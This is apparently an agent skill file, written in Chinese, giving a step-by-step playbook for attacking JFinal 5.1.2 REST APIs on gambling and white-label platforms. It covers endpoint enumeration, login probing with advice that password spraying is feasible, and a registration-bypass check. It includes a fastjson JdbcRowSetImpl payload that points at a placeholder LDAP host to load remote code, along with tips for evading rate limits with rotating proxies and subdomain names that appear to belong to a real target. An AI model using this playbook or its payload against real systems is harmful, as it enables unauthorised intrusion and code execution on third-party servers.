---
name: kbc-jfinal-api-auth-audit
description: JFinal（5.x）REST API 认证面审计与攻击流程：识别端点存在性（404 双层差异）、JSON-only 登录面探测、token 鉴权头规范、注册面关闭判断、弱口令与用户名枚举测试、fastjson 反序列化探测。用于打 JFinal 5.1.2 业务 API（赌博/白标平台常见）。
---
# JFinal 5.1.2 认证面审计

## whenToUse
目标响应含 `Powered by JFinal 5.1.2`，且存在 `/api/user/login`、`/api/user/profile` 等 REST 端点。

## 端点存在性三态判命（JFinal + CF 前置）
| 现象 | 含义 |
|---|---|
| GET 返回 404 HTML，body 含 `<a href='https://gitee.com/jfinal/jfinal'>Powered by JFinal 5.1.2</a>` | 路由未注册 |
| POST 返回 `{"state":"fail","msg":"404 Not Found"}` | 容器层 404（未命中 controller） |
| POST 返回**空体**或业务 JSON | action 存在 |

实测：`/api/user/getInfo`、`/api/user/save` 的 POST 空体 = action 存在但参数/鉴权不满足，是重点枚举点。

## 登录面
- **只认 application/json**：form 编码会返回 `{"code":500,"message":"登录异常: syntax error, pos 8, line 1, column ...username=..."}`（body 被整体反序列化）。
- 空 body：`{"code":500,"message":"登录异常: null"}`。
- 凭据错误：`{"code":400,"message":"用户名或密码错误"}`，admin 与随机用户响应一致 → **无用户名枚举**。
- 无锁定/无验证码（快速 7 次均 400 无减速）→ 慢速喷洒可行，但需先有有效用户名。

## 鉴权
- `POST/GET /api/user/profile` 无头返回 `{"code":401,"message":"未提供鉴权 Token"}`。
- CORS 暴露 `access-control-allow-headers: x-requested-with, accept, authorization, content-type, token` → 头名可能是 `Authorization` 或 `token`。

## 注册面
- `POST /api/user/register` 固定 `{"code":403,"message":"公开注册已关闭，请联系管理员开通账号"}`，带 role/isAdmin 等覆盖字段无效。

## fastjson 反序列化探测（JFinal 常用 fastjson 做参数绑定）
```json
{"@type":"java.lang.AutoCloseable","@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://LDAP_HOST:1389/Exploit","autoCommit":true}
```
先测 `{"@type":"java.lang.Class","val":"com.example.X"}` 看是否回显 `autoType is not supported` 或类加载报错。

## 坑点
- 走 CF 时同一 IP 频繁请求会 429，代理轮换 + ≥3s/次。
- 三子域（如 qiunidasiwo/aapp/xd）同后端，任一域命中即通用。
